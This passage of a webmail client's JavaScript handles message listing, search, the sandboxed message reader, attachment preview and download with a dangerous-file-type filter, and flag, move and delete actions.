    if (!resetList && listCursor) requestParams.cursor = listCursor;
    listLoading = true;
    if (resetList) {
      messageHeaders = [];
      listCursor = '';
      listHasMore = false;
    }
    updateListHeader();
    renderListLoadingSkeleton();
    providerCall(profile.provider, 'listMessages', requestParams, function (errorCode, result) {
      listLoading = false;
      if (errorCode) {
        updateListHeader();
        renderListError(errorCode);
        showErrorBanner('Messages could not be loaded: ' + describeProviderError(errorCode));
        return;
      }
      var incomingMessages = result && Array.isArray(result.messages) ? result.messages : [];
      var normalizedIncoming = incomingMessages.map(normalizeHeaderRow).filter(Boolean);
      messageHeaders = resetList ? normalizedIncoming : messageHeaders.concat(normalizedIncoming);
      listCursor = result && result.nextCursor ? String(result.nextCursor) : '';
      listHasMore = !!listCursor;
      listLastRefreshedAt = Date.now();
      updateLastUpdatedLabel();
      renderList();
    });
  }

  function runSearch(queryText) {
    var trimmedQuery = asString(queryText).trim();
    searchQuery = trimmedQuery;
    var searchClearButton = byId('wmc-search-clear-btn');
    if (searchClearButton) searchClearButton.hidden = !trimmedQuery;
    if (!trimmedQuery) {
      if (activeFolderRole === 'drafts') { renderList(); return; }
      loadMessages(true);
      return;
    }
    if (activeFolderRole === 'drafts') {
      renderList();
      return;
    }
    var profile = getActiveMailboxProfile();
    var folder = getFolderByPath(activeFolderPath);
    if (!profile || !folder) return;
    if (!isProviderOperationSupported(profile.provider, 'searchMessages')) {
      showToast('Full search ' + capabilityUnavailableMessage(profile.provider, 'searchMessages').replace(/^Unavailable - /, 'is '), 'warning');
      var loweredLocalQuery = trimmedQuery.toLowerCase();
      messageHeaders = messageHeaders.filter(function (header) {
        var haystack = [header.subject, header.from.name, header.from.email, header.preview].join(' ').toLowerCase();
        return haystack.indexOf(loweredLocalQuery) !== -1;
      });
      renderList();
      return;
    }
    listLoading = true;
    renderListLoadingSkeleton();
    providerCall(profile.provider, 'searchMessages', {
      connectionId: profile.connectionId,
      folder: folder.path,
      criteria: { text: trimmedQuery },
      limit: workspaceState.preferences.pageSize || DEFAULT_PAGE_SIZE
    }, function (errorCode, result) {
      listLoading = false;
      if (errorCode) {
        renderListError(errorCode);
        showErrorBanner('Search failed: ' + describeProviderError(errorCode));
        return;
      }
      var foundMessages = result && Array.isArray(result.messages) ? result.messages : [];
      messageHeaders = foundMessages.map(normalizeHeaderRow).filter(Boolean);
      listHasMore = false;
      renderList();
    });
  }

  /* ── Bulk selection bar ─────────────────────────────────── */
  function updateBulkBar() {
    var bulkBar = byId('wmc-list-bulk');
    if (!bulkBar) return;
    var selectedCount = Object.keys(bulkSelectedUids).length;
    bulkBar.hidden = !(permissions.canEdit && selectedCount > 0);
    if (bulkBar.hidden) return;
    var visibleHeaders = getVisibleHeaders();
    var selectAllBox = byId('wmc-select-all');
    if (selectAllBox) {
      selectAllBox.checked = visibleHeaders.length > 0 && selectedCount === visibleHeaders.length;
      selectAllBox.disabled = visibleHeaders.length === 0;
    }
    var activeProfile = getActiveMailboxProfile();
    var providerId = activeProfile ? activeProfile.provider : '';
    var isDraftFolder = activeFolderRole === 'drafts';
    var toggleReadButton = byId('wmc-bulk-toggle-read-btn');
    var toggleFlagButton = byId('wmc-bulk-toggle-flag-btn');
    var moveButton = byId('wmc-bulk-move-btn');
    var deleteButton = byId('wmc-bulk-delete-btn');
    if (toggleReadButton) toggleReadButton.hidden = isDraftFolder;
    if (toggleFlagButton) toggleFlagButton.hidden = isDraftFolder;
    if (moveButton) moveButton.hidden = isDraftFolder;
    if (deleteButton) deleteButton.textContent = isDraftFolder ? 'Delete drafts' : 'Delete';
    var canSetFlags = isProviderOperationSupported(providerId, 'setFlags');
    if (toggleReadButton && !isDraftFolder) {
      toggleReadButton.disabled = !canSetFlags;
      toggleReadButton.title = canSetFlags ? '' : capabilityUnavailableMessage(providerId, 'setFlags');
    }
    if (toggleFlagButton && !isDraftFolder) {
      toggleFlagButton.disabled = !canSetFlags;
      toggleFlagButton.title = canSetFlags ? '' : capabilityUnavailableMessage(providerId, 'setFlags');
    }
    if (moveButton && !isDraftFolder) {
      var canMove = isProviderOperationSupported(providerId, 'moveMessages');
      moveButton.disabled = !canMove;
      moveButton.title = canMove ? '' : capabilityUnavailableMessage(providerId, 'moveMessages');
    }
    if (deleteButton) {
      var canDelete = isDraftFolder || isProviderOperationSupported(providerId, 'deleteMessages');
      deleteButton.disabled = !canDelete;
      deleteButton.title = canDelete ? '' : capabilityUnavailableMessage(providerId, 'deleteMessages');
    }
  }

  function setBulkSelectionForUid(uidText, isSelected) {
    if (isSelected) bulkSelectedUids[uidText] = true;
    else delete bulkSelectedUids[uidText];
    updateBulkBar();
  }

  function setSelectAllVisible(isSelected) {
    var visibleHeaders = getVisibleHeaders();
    bulkSelectedUids = {};
    if (isSelected) visibleHeaders.forEach(function (header) { bulkSelectedUids[header.uid] = true; });
    renderList();
  }

  /* ── Message detail and reader ──────────────────────────── */
  function normalizeMessageDetail(resultValue, fallbackUid) {
    var detail = isPlainObject(resultValue) ? resultValue : {};
    var headers = normalizeHeaderRow(detail.headers) || normalizeHeaderRow({ uid: fallbackUid, subject: '(no subject)' });
    return {
      headers: headers,
      html: asString(detail.html),
      text: asString(detail.text),
      attachments: Array.isArray(detail.attachments) ? detail.attachments.map(function (attachment) {
        return {
          id: asTrimmedString(attachment.id),
          name: asTrimmedString(attachment.name) || 'attachment',
          type: asTrimmedString(attachment.type) || 'application/octet-stream',
          size: asNonNegativeNumber(attachment.size, 0),
          contentId: asTrimmedString(attachment.contentId),
          inline: !!attachment.inline
        };
      }) : [],
      inlineImages: isPlainObject(detail.inlineImages) ? detail.inlineImages : {}
    };
  }

  function resetReaderToEmpty(titleText, hintText) {
    var content = byId('wmc-reader-content');
    var emptyBox = byId('wmc-reader-empty');
    var loadingBox = byId('wmc-reader-loading');
    if (content) content.hidden = true;
    if (loadingBox) loadingBox.hidden = true;
    if (emptyBox) emptyBox.hidden = false;
    var titleElement = byId('wmc-reader-empty-title');
    var hintElement = byId('wmc-reader-empty-hint');
    if (titleElement) titleElement.textContent = titleText || 'No message selected';
    if (hintElement) hintElement.textContent = hintText || 'Choose a message from the list to read it here.';
  }

  function selectMessage(uidValue) {
    var uidText = asString(String(uidValue == null ? '' : uidValue));
    if (!uidText) return;
    if (uidText.indexOf('draft:') === 0) {
      openCompose({ mode: 'draft', draftId: uidText.slice('draft:'.length) });
      return;
    }
    var profile = getActiveMailboxProfile();
    if (!profile) return;
    selectedMessageUid = uidText;
    selectedMessage = null;
    readerAllowRemoteImages = false;
    readerLoading = true;
    renderList();
    var content = byId('wmc-reader-content');
    var emptyBox = byId('wmc-reader-empty');
    var loadingBox = byId('wmc-reader-loading');
    if (content) content.hidden = true;
    if (emptyBox) emptyBox.hidden = true;
    if (loadingBox) loadingBox.hidden = false;
    var appRoot = byId('wmc-app');
    if (appRoot) appRoot.classList.add('wmc-reading');
    providerCall(profile.provider, 'getMessage', {
      connectionId: profile.connectionId,
      folder: activeFolderPath,
      uid: uidText
    }, function (errorCode, result) {
      readerLoading = false;
      if (loadingBox) loadingBox.hidden = true;
      if (errorCode) {
        selectedMessage = null;
        if (emptyBox) emptyBox.hidden = false;
        var titleElement = byId('wmc-reader-empty-title');
        var hintElement = byId('wmc-reader-empty-hint');
        if (titleElement) titleElement.textContent = 'Message could not be loaded';
        if (hintElement) hintElement.textContent = describeProviderError(errorCode);
        return;
      }
      selectedMessage = normalizeMessageDetail(result, uidText);
      renderReader();
      markMessageReadInBackground(uidText);
    });
  }

  function markMessageReadInBackground(uidText) {
    var profile = getActiveMailboxProfile();
    if (!profile || !permissions.canEdit) return;
    if (!isProviderOperationSupported(profile.provider, 'setFlags')) return;
    var header = messageHeaders.find(function (candidate) { return candidate.uid === uidText; });
    if (!header || header.isRead) return;
    header.isRead = true;
    var folder = getFolderByPath(activeFolderPath);
    if (folder && folder.unreadCount > 0) folder.unreadCount -= 1;
    renderFolderList();
    renderList();
    providerCall(profile.provider, 'setFlags', {
      connectionId: profile.connectionId,
      folder: activeFolderPath,
      uids: [uidText],
      add: ['\\Seen'],
      remove: []
    }, function () { /* optimistic UI; the next refresh reconciles */ });
  }

  function setButtonDisabledWithReason(elementId, shouldDisable, reasonText) {
    var button = byId(elementId);
    if (!button) return;
    button.disabled = !!shouldDisable;
    if (shouldDisable) {
      button.title = reasonText || 'Unavailable';
      button.setAttribute('data-reason', reasonText || 'Unavailable');
    } else {
      button.removeAttribute('data-reason');
    }
  }

  function renderReader() {
    if (!selectedMessage) { resetReaderToEmpty(); return; }
    var profile = getActiveMailboxProfile();
    var providerId = profile ? profile.provider : '';
    var headers = selectedMessage.headers;
    var content = byId('wmc-reader-content');
    var emptyBox = byId('wmc-reader-empty');
    if (emptyBox) emptyBox.hidden = true;
    if (content) content.hidden = false;

    byId('wmc-reader-subject').textContent = headers.subject || '(no subject)';
    var senderName = headers.from.name || headers.from.email || '(unknown sender)';
    byId('wmc-reader-from-name').textContent = senderName;
    byId('wmc-reader-from-email').textContent = headers.from.email ? '<' + headers.from.email + '>' : '';
    var recipientParts = [];
    if (headers.to.length) recipientParts.push('To: ' + headers.to.map(formatRecipientForInput).join(', '));
    if (headers.cc.length) recipientParts.push('Cc: ' + headers.cc.map(formatRecipientForInput).join(', '));
    byId('wmc-reader-to-line').textContent = recipientParts.join('  ·  ');
    byId('wmc-reader-date').textContent = formatFullDate(headers.date);

    var avatarElement = byId('wmc-reader-avatar');
    avatarElement.textContent = buildInitials(senderName);
    avatarElement.style.background = avatarColorFor(headers.from.email || senderName);

    var canSend = permissions.canEdit && isProviderOperationSupported(providerId, 'sendMessage');
    var sendReason = canSend ? '' : capabilityUnavailableMessage(providerId, 'sendMessage');
    setButtonDisabledWithReason('wmc-reply-btn', !canSend, sendReason);
    setButtonDisabledWithReason('wmc-reply-all-btn', !canSend, sendReason);
    setButtonDisabledWithReason('wmc-forward-btn', !canSend, sendReason);

    var canSetFlags = permissions.canEdit && isProviderOperationSupported(providerId, 'setFlags');
    var flagReason = canSetFlags ? '' : capabilityUnavailableMessage(providerId, 'setFlags');
    setButtonDisabledWithReason('wmc-star-btn', !canSetFlags, flagReason);
    setButtonDisabledWithReason('wmc-unread-btn', !canSetFlags, flagReason);
    var starButton = byId('wmc-star-btn');
    if (starButton) {
      starButton.classList.toggle('is-active', !!headers.isFlagged);
      if (canSetFlags) starButton.title = headers.isFlagged ? 'Remove flag' : 'Flag message';
    }

    var canMove = permissions.canEdit && isProviderOperationSupported(providerId, 'moveMessages');
    setButtonDisabledWithReason('wmc-move-btn', !canMove, capabilityUnavailableMessage(providerId, 'moveMessages'));
    var canDelete = permissions.canEdit && isProviderOperationSupported(providerId, 'deleteMessages');
    setButtonDisabledWithReason('wmc-delete-btn', !canDelete, capabilityUnavailableMessage(providerId, 'deleteMessages'));

    var printButton = byId('wmc-print-btn');
    if (printButton) { printButton.disabled = false; printButton.title = 'Print / export PDF'; }

    var capabilityNote = byId('wmc-reader-capability-note');
    if (capabilityNote) {
      var missingActions = [];
      if (!permissions.canEdit) missingActions.push('editing is disabled in this session');
      else {
        if (!canSend) missingActions.push('reply and forward need the send capability');
        if (!canSetFlags) missingActions.push('flags need the flag capability');
        if (!canMove) missingActions.push('move needs the move capability');
        if (!canDelete) missingActions.push('delete needs the delete capability');
      }
      capabilityNote.hidden = missingActions.length === 0;
      capabilityNote.textContent = missingActions.length ? 'Some actions are disabled: ' + missingActions.join('; ') + '.' : '';
    }

    renderReaderBody();
    renderReaderAttachments();
  }

  function buildInlineImageMap(messageDetail) {
    var inlineImageMap = {};
    if (isPlainObject(messageDetail.inlineImages)) {
      Object.keys(messageDetail.inlineImages).forEach(function (contentId) {
        var value = messageDetail.inlineImages[contentId];
        if (typeof value === 'string' && /^data:image\//i.test(value)) inlineImageMap[contentId] = value;
      });
    }
    (messageDetail.attachments || []).forEach(function (attachment) {
      if (attachment.contentId && typeof attachment.url === 'string' && /^data:image\//i.test(attachment.url)) {
        inlineImageMap[attachment.contentId] = attachment.url;
      }
    });
    return inlineImageMap;
  }

  function renderReaderBody() {
    if (!selectedMessage) return;
    var rawBodyHtml = selectedMessage.html;
    if (!rawBodyHtml && selectedMessage.text) rawBodyHtml = plainTextToSafeHtml(selectedMessage.text);
    if (!rawBodyHtml) rawBodyHtml = '<p>This message has no body content.</p>';
    var allowRemoteImagesNow = readerAllowRemoteImages || !workspaceState.preferences.blockRemoteImages;
    var sanitizeResult = sanitizeEmailHtml(rawBodyHtml, {
      allowRemoteImages: allowRemoteImagesNow,
      inlineImageMap: buildInlineImageMap(selectedMessage)
    });
    console.log('[WMC] sanitized message elements=' + sanitizeResult.counters.strippedElements +
      ' attributes=' + sanitizeResult.counters.strippedAttributes +
      ' remoteImagesBlocked=' + sanitizeResult.counters.blockedRemoteImages);
    var remoteBanner = byId('wmc-remote-banner');
    if (remoteBanner) remoteBanner.hidden = !(sanitizeResult.hasRemoteImages && !allowRemoteImagesNow);
    var frame = byId('wmc-email-frame');
    if (frame) {
      frame.setAttribute('sandbox', 'allow-same-origin');
      frame.setAttribute('referrerpolicy', 'no-referrer');
      var frameDocument = buildEmailFrameDocument(sanitizeResult.html, { allowRemoteImages: allowRemoteImagesNow });
      try {
        frame.srcdoc = frameDocument;
      } catch (error) {
        frame.setAttribute('srcdoc', frameDocument);
      }
    }
  }

  function loadRemoteImagesForCurrentMessage() {
    if (!selectedMessage) return;
    readerAllowRemoteImages = true;
    renderReaderBody();
    showToast('Remote images are allowed for this message only.', 'info');
  }

  function attachEmailFrameInterception(frame) {
    if (!frame || frame.getAttribute('data-wmc-frame-wired') === '1') return;
    frame.setAttribute('data-wmc-frame-wired', '1');
    frame.addEventListener('load', function () {
      try {
        var frameDocument = frame.contentDocument;
        if (!frameDocument) return;
        frameDocument.addEventListener('click', function (event) {
          var targetElement = event.target;
          while (targetElement && targetElement !== frameDocument && (!targetElement.tagName || targetElement.tagName.toUpperCase() !== 'A')) {
            targetElement = targetElement.parentNode;
          }
          if (!targetElement || targetElement === frameDocument) return;
          event.preventDefault();
          handleEmailLinkClick(targetElement.getAttribute('href') || '');
        });
      } catch (error) { /* frame not accessible - ignore */ }
    });
  }

  function handleEmailLinkClick(rawHref) {
    var href = asTrimmedString(rawHref);
    if (!isSafeLinkUrl(href)) {
      showToast('Blocked an unsafe link from the message.', 'warning');
      return;
    }
    openConfirmModal({
      title: 'Open link?',
      bodyHtml: '<p class="wmc-confirm-text">This link was found inside the message. The destination is shown below. Open it only if you trust the sender.</p>' +
        '<div class="wmc-confirm-link">' + escapeHtmlText(href) + '</div>',
      confirmLabel: 'Open link',
      onConfirm: function () { openExternalUrl(href); }
    });
  }

  function openExternalUrl(urlValue) {
    var url = asTrimmedString(urlValue);
    if (!url) return;
    if (window.tool && typeof window.tool.openUrl === 'function') {
      try { window.tool.openUrl(url); return; } catch (error) { /* fall through */ }
    }
    try { window.open(url, '_blank', 'noopener'); } catch (error) { showToast('The link could not be opened.', 'error'); }
  }

  /* ── Attachments in the reader ──────────────────────────── */
  function attachmentExtension(fileName) {
    var name = asTrimmedString(fileName).toLowerCase();
    var dotIndex = name.lastIndexOf('.');
    return dotIndex === -1 ? '' : name.slice(dotIndex + 1);
  }

  function isPreviewableAttachment(type, fileName) {
    var loweredType = asTrimmedString(type).toLowerCase();
    var extension = attachmentExtension(fileName);
    if (loweredType === 'text/plain' || loweredType === 'text/csv') return true;
    if (loweredType === 'image/png' || loweredType === 'image/jpeg' || loweredType === 'image/gif' || loweredType === 'image/webp') return true;
    if (!loweredType) return ['txt', 'csv', 'png', 'jpg', 'jpeg', 'gif', 'webp'].indexOf(extension) !== -1;
    return false;
  }

  function isDangerousAttachment(type, fileName) {
    var loweredType = asTrimmedString(type).toLowerCase();
    var extension = attachmentExtension(fileName);
    var dangerousTypes = {
      'text/html': true, 'application/xhtml+xml': true, 'image/svg+xml': true,
      'application/javascript': true, 'text/javascript': true,
      'application/x-msdownload': true, 'application/x-shockwave-flash': true
    };
    if (dangerousTypes[loweredType]) return true;
    return ['html', 'htm', 'svg', 'js', 'mjs', 'exe', 'bat', 'cmd', 'scr', 'vbs', 'ps1', 'jar', 'msi', 'sh', 'com', 'pif'].indexOf(extension) !== -1;
  }

  function isSafeDownloadUrl(urlValue) {
    var url = asTrimmedString(urlValue);
    if (!url) return false;
    if (/^https:\/\//i.test(url)) return true;
    if (/^blob:/i.test(url)) return true;
    if (/^data:(text\/plain|text\/csv|image\/(png|jpeg|jpg|gif|webp)|application\/pdf)[;,]/i.test(url)) return true;
    return false;
  }

  function renderReaderAttachments() {
    var attachmentsBox = byId('wmc-attachments');
    var attachmentList = byId('wmc-attachment-list');
    if (!attachmentsBox || !attachmentList) return;
    attachmentList.innerHTML = '';
    var visibleAttachments = selectedMessage ? selectedMessage.attachments.filter(function (attachment) { return !attachment.inline; }) : [];
    if (!visibleAttachments.length) { attachmentsBox.hidden = true; return; }
    attachmentsBox.hidden = false;
    visibleAttachments.forEach(function (attachment) {
      var chip = document.createElement('div');
      chip.className = 'wmc-attachment-chip';
      chip.innerHTML = '<span class="wmc-attachment-name" title="' + escapeHtmlText(attachment.name) + '">' + escapeHtmlText(attachment.name) + '</span>' +
        '<span class="wmc-attachment-size">' + escapeHtmlText(formatBytes(attachment.size)) + '</span>' +
        '<span class="wmc-attachment-actions"></span>';
      var actionsBox = chip.querySelector('.wmc-attachment-actions');
      if (isPreviewableAttachment(attachment.type, attachment.name)) {
        var previewButton = document.createElement('button');
        previewButton.type = 'button';
        previewButton.className = 'wmc-btn wmc-btn-ghost wmc-btn-xs';
        previewButton.textContent = 'Preview';
        previewButton.addEventListener('click', function () { previewAttachment(attachment); });
        actionsBox.appendChild(previewButton);
      }
      var downloadButton = document.createElement('button');
      downloadButton.type = 'button';
      downloadButton.className = 'wmc-btn wmc-btn-ghost wmc-btn-xs';
      downloadButton.textContent = 'Download';
      downloadButton.addEventListener('click', function () { downloadAttachment(attachment); });
      actionsBox.appendChild(downloadButton);
      attachmentList.appendChild(chip);
    });
  }

  function fetchAttachmentUrl(attachment, callback) {
    var profile = getActiveMailboxProfile();
    if (!profile || !selectedMessage) { callback('not_connected', null); return; }
    providerCall(profile.provider, 'getAttachment', {
      connectionId: profile.connectionId,
      folder: activeFolderPath,
      uid: selectedMessage.headers.uid,
      attachmentId: attachment.id
    }, callback);
  }

  function previewAttachment(attachment) {
    if (!isPreviewableAttachment(attachment.type, attachment.name)) {
      showToast('Preview is not available for this file type.', 'warning');
      return;
    }
    if (isDangerousAttachment(attachment.type, attachment.name)) {
      showToast('Preview is blocked for HTML and SVG files.', 'warning');
      return;
    }
    fetchAttachmentUrl(attachment, function (errorCode, result) {
      if (errorCode) { showToast('Preview failed: ' + describeProviderError(errorCode), 'error'); return; }
      var fileUrl = result && typeof result.url === 'string' ? result.url : '';
      var fileType = result && result.type ? asTrimmedString(result.type).toLowerCase() : asTrimmedString(attachment.type).toLowerCase();
      var dataTextMatch = /^data:text\/(plain|csv)[;,]/i.exec(fileUrl);
      if (dataTextMatch) {
        var previewText = decodeDataUrlText(fileUrl);
        openInfoModal({
          title: 'Attachment preview - ' + attachment.name,
          bodyHtml: '<p class="wmc-confirm-text">Plain-text preview (first 5000 characters):</p><pre class="wmc-preview-text">' + escapeHtmlText(previewText.slice(0, 5000)) + '</pre>'
        });
        return;
      }
      if (/^data:image\/(png|jpeg|jpg|gif|webp);base64,/i.test(fileUrl)) {
        openInfoModal({
          title: 'Attachment preview - ' + attachment.name,
          bodyHtml: '<p class="wmc-confirm-text">Image preview (' + escapeHtmlText(formatBytes(attachment.size)) + '):</p>' +
            '<img class="wmc-preview-image" alt="' + escapeHtmlText(attachment.name) + '" src="' + escapeHtmlText(fileUrl) + '">'
        });
        return;
      }
      openInfoModal({
        title: 'Attachment preview - ' + attachment.name,
        bodyHtml: '<p class="wmc-confirm-text">This attachment is stored externally (' + escapeHtmlText(fileType || 'unknown type') + '). ' +
          'Inline preview is available only for plain text and safe image content. Use Download to open it after saving.</p>'
      });
    });
  }

  function decodeDataUrlText(dataUrl) {
    try {
      var commaIndex = dataUrl.indexOf(',');
      if (commaIndex === -1) return '';
      var headerPart = dataUrl.slice(0, commaIndex);
      var payload = dataUrl.slice(commaIndex + 1);
      if (/;base64/i.test(headerPart)) return decodeURIComponent(escape(window.atob(payload)));
      return decodeURIComponent(payload);
    } catch (error) {
      return '';
    }
  }

  function downloadAttachment(attachment) {
    if (isDangerousAttachment(attachment.type, attachment.name)) {
      openInfoModal({
        title: 'Attachment blocked',
        bodyHtml: '<p class="wmc-confirm-text"><strong>' + escapeHtmlText(attachment.name) + '</strong> is an HTML, SVG or executable file type. ' +
          'For safety the webmail client does not open these files directly. If you trust the sender, download the file through the mailbox provider in your browser and open it only ' +
          'after checking it with your security software.</p>'
      });
      return;
    }
    fetchAttachmentUrl(attachment, function (errorCode, result) {
      if (errorCode) { showToast('Download failed: ' + describeProviderError(errorCode), 'error'); return; }
      var fileUrl = result && typeof result.url === 'string' ? result.url.trim() : '';
      if (!fileUrl) { showToast('The attachment has no download URL.', 'error'); return; }
      if (!isSafeDownloadUrl(fileUrl)) {
        showToast('The attachment URL was blocked for safety.', 'error');
        return;
      }
      openExternalUrl(fileUrl);
    });
  }

  /* ── Message actions ────────────────────────────────────── */
  function toggleFlagForUid(uidText) {
    var profile = getActiveMailboxProfile();
    if (!profile || !permissions.canEdit) return;
    if (!isProviderOperationSupported(profile.provider, 'setFlags')) {
      showToast(capabilityUnavailableMessage(profile.provider, 'setFlags'), 'warning');
      return;
    }
    var header = messageHeaders.find(function (candidate) { return candidate.uid === uidText; });
    var currentFlaggedState = header ? header.isFlagged : !!(selectedMessage && selectedMessage.headers.uid === uidText && selectedMessage.headers.isFlagged);
    var nextFlaggedState = !currentFlaggedState;
    providerCall(profile.provider, 'setFlags', {
      connectionId: profile.connectionId,
      folder: activeFolderPath,
      uids: [uidText],
      add: nextFlaggedState ? ['\\Flagged'] : [],
      remove: nextFlaggedState ? [] : ['\\Flagged']
    }, function (errorCode) {
      if (errorCode) { showToast('Flag update failed: ' + describeProviderError(errorCode), 'error'); return; }
      if (header) header.isFlagged = nextFlaggedState;
      if (selectedMessage && selectedMessage.headers.uid === uidText) {
        selectedMessage.headers.isFlagged = nextFlaggedState;
        renderReader();
      }
      renderList();
    });
  }

  function markSelectedMessageUnread() {
    var profile = getActiveMailboxProfile();
    if (!profile || !selectedMessage || !permissions.canEdit) return;
    if (!isProviderOperationSupported(profile.provider, 'setFlags')) {
      showToast(capabilityUnavailableMessage(profile.provider, 'setFlags'), 'warning');
      return;
    }
    var uidText = selectedMessage.headers.uid;
    providerCall(profile.provider, 'setFlags', {
      connectionId: profile.connectionId,
      folder: activeFolderPath,
      uids: [uidText],
      add: [],
      remove: ['\\Seen']
    }, function (errorCode) {
      if (errorCode) { showToast('Update failed: ' + describeProviderError(errorCode), 'error'); return; }
      var header = messageHeaders.find(function (candidate) { return candidate.uid === uidText; });
      if (header) header.isRead = false;
      var folder = getFolderByPath(activeFolderPath);
      if (folder) folder.unreadCount = (folder.unreadCount || 0) + 1;
      selectedMessageUid = '';
      selectedMessage = null;
      var appRoot = byId('wmc-app');
      if (appRoot) appRoot.classList.remove('wmc-reading');
      resetReaderToEmpty('No message selected', 'Choose a message from the list to read it here.');
      renderFolderList();
      renderList();
      showToast('Marked as unread.', 'success');
    });
  }

  function markBulkMessagesRead() {
    var profile = getActiveMailboxProfile();
    if (!profile || !permissions.canEdit || activeFolderRole === 'drafts') return;
    if (!isProviderOperationSupported(profile.provider, 'setFlags')) {
      showToast(capabilityUnavailableMessage(profile.provider, 'setFlags'), 'warning');
      return;
    }
    var selectedUids = Object.keys(bulkSelectedUids);
    if (!selectedUids.length) return;
    var hasUnreadSelected = selectedUids.some(function (uidText) {
      var header = messageHeaders.find(function (candidate) { return candidate.uid === uidText; });
      return header && !header.isRead;
    });
    providerCall(profile.provider, 'setFlags', {
      connectionId: profile.connectionId,
      folder: activeFolderPath,
      uids: selectedUids,
      add: hasUnreadSelected ? ['\\Seen'] : [],
      remove: hasUnreadSelected ? [] : ['\\Seen']
    }, function (errorCode) {
      if (errorCode) { showToast('Update failed: ' + describeProviderError(errorCode), 'error'); return; }
      selectedUids.forEach(function (uidText) {
        var header = messageHeaders.find(function (candidate) { return candidate.uid === uidText; });
        if (header) header.isRead = hasUnreadSelected;
        if (selectedMessage && selectedMessage.headers.uid === uidText) selectedMessage.headers.isRead = hasUnreadSelected;
      });
      bulkSelectedUids = {};
      renderList();
      refreshFoldersQuietly();
      showToast(hasUnreadSelected ? 'Marked as read.' : 'Marked as unread.', 'success');
    });
  }

  function flagBulkMessages() {
    var profile = getActiveMailboxProfile();
    if (!profile || !permissions.canEdit || activeFolderRole === 'drafts') return;
    if (!isProviderOperationSupported(profile.provider, 'setFlags')) {
      showToast(capabilityUnavailableMessage(profile.provider, 'setFlags'), 'warning');
      return;
    }
    var selectedUids = Object.keys(bulkSelectedUids);
    if (!selectedUids.length) return;
    var hasUnflaggedSelected = selectedUids.some(function (uidText) {
      var header = messageHeaders.find(function (candidate) { return candidate.uid === uidText; });
      return header && !header.isFlagged;
    });
    providerCall(profile.provider, 'setFlags', {
      connectionId: profile.connectionId,
      folder: activeFolderPath,
      uids: selectedUids,
      add: hasUnflaggedSelected ? ['\\Flagged'] : [],
      remove: hasUnflaggedSelected ? [] : ['\\Flagged']
    }, function (errorCode) {
      if (errorCode) { showToast('Update failed: ' + describeProviderError(errorCode), 'error'); return; }
      selectedUids.forEach(function (uidText) {
        var header = messageHeaders.find(function (candidate) { return candidate.uid === uidText; });
        if (header) header.isFlagged = hasUnflaggedSelected;
        if (selectedMessage && selectedMessage.headers.uid === uidText) selectedMessage.headers.isFlagged = hasUnflaggedSelected;
      });
      bulkSelectedUids = {};
      renderList();
      if (selectedMessage) renderReader();
      showToast(hasUnflaggedSelected ? 'Messages flagged.' : 'Flags removed.', 'success');
    });
  }

  function openMoveModal(uidList) {
    var profile = getActiveMailboxProfile();
    if (!profile) return;
    if (!isProviderOperationSupported(profile.provider, 'moveMessages')) {
      showToast(capabilityUnavailableMessage(profile.provider, 'moveMessages'), 'warning');
      return;
    }
    var destinationFolders = folderList.filter(function (folder) {
      return folder.path !== activeFolderPath && folder.role !== 'drafts';
    });
    if (!destinationFolders.length) { showToast('There is no other folder to move to.', 'warning'); return; }
    var destinationsMarkup = destinationFolders.map(function (folder) {
      return '<button type="button" class="wmc-btn wmc-btn-ghost" data-move-target="' + escapeHtmlText(folder.path) + '">' + escapeHtmlText(folder.name) + '</button>';
    }).join('');
    openModal({
      title: 'Move to folder',
      bodyHtml: '<p class="wmc-confirm-text">Move ' + uidList.length + ' message(s) to:</p><div class="wmc-form-toggle-row">' + destinationsMarkup + '</div>',
      footerHtml: '<button type="button" class="wmc-btn wmc-btn-ghost" data-modal-cancel="1">Cancel</button>',
      onOpen: function (modalBody) {
        modalBody.querySelectorAll('[data-move-target]').forEach(function (button) {
          button.addEventListener('click', function () {
            var targetFolderPath = button.getAttribute('data-move-target');
            closeModal();
            performMoveMessages(uidList, targetFolderPath);
          });
        });
      }
    });
  }

  function performMoveMessages(uidList, targetFolderPath) {
    var profile = getActiveMailboxProfile();
    if (!profile) return;
    providerCall(profile.provider, 'moveMessages', {
      connectionId: profile.connectionId,
      folder: activeFolderPath,
      uids: uidList,
      targetFolder: targetFolderPath
    }, function (errorCode) {
      if (errorCode) { showToast('Move failed: ' + describeProviderError(errorCode), 'error'); return; }
      bulkSelectedUids = {};
      var movedSet = {};
      uidList.forEach(function (uidText) { movedSet[String(uidText)] = true; });
      messageHeaders = messageHeaders.filter(function (header) { return !movedSet[header.uid]; });
      if (selectedMessage && movedSet[selectedMessage.headers.uid]) {
        selectedMessageUid = '';
        selectedMessage = null;
        var appRoot = byId('wmc-app');
        if (appRoot) appRoot.classList.remove('wmc-reading');
        resetReaderToEmpty('No message selected', 'Choose a message from the list to read it here.');
      }
      renderList();
      refreshFoldersQuietly();
      var destinationFolder = getFolderByPath(targetFolderPath);
      showToast('Moved ' + uidList.length + ' message(s) to ' + (destinationFolder ? destinationFolder.name : targetFolderPath) + '.', 'success');
    });
  }

  function deleteLocalDraftsFlow(uidList) {
    var draftIds = uidList.map(function (uidText) {
      return uidText.indexOf('draft:') === 0 ? uidText.slice('draft:'.length) : '';
    }).filter(Boolean);
    if (!draftIds.length) return;
    var runDelete = function () {
      var changeSaved = runWorkspaceTransaction(function () {
        workspaceState.drafts = workspaceState.drafts.filter(function (draft) { return draftIds.indexOf(draft.id) === -1; });
      });
      if (!changeSaved) return;
      bulkSelectedUids = {};
      renderFolderList();
      renderList();
      showToast('Draft(s) deleted.', 'success');
    };
    if (workspaceState.preferences.confirmBeforeDelete) {
      openConfirmModal({
        title: 'Delete draft?',
        bodyHtml: '<p class="wmc-confirm-text">Delete ' + draftIds.length + ' draft(s)? This cannot be undone.</p>',
        confirmLabel: 'Delete',
        danger: true,
        onConfirm: runDelete
      });
    } else {
      runDelete();
    }
  }

  function deleteMessagesFlow(uidList) {
    if (!uidList || !uidList.length) return;
    var profile = getActiveMailboxProfile();
    if (!profile) return;
    if (activeFolderRole === 'drafts') { deleteLocalDraftsFlow(uidList); return; }
    if (!isProviderOperationSupported(profile.provider, 'deleteMessages')) {
      showToast(capabilityUnavailableMessage(profile.provider, 'deleteMessages'), 'warning');
      return;
    }
    var isTrashFolder = activeFolderRole === 'trash';
    var deleteMode = isTrashFolder ? 'permanent' : 'trash';
    var runDelete = function () {
      providerCall(profile.provider, 'deleteMessages', {
        connectionId: profile.connectionId,
        folder: activeFolderPath,
        uids: uidList,
        mode: deleteMode
      }, function (errorCode) {
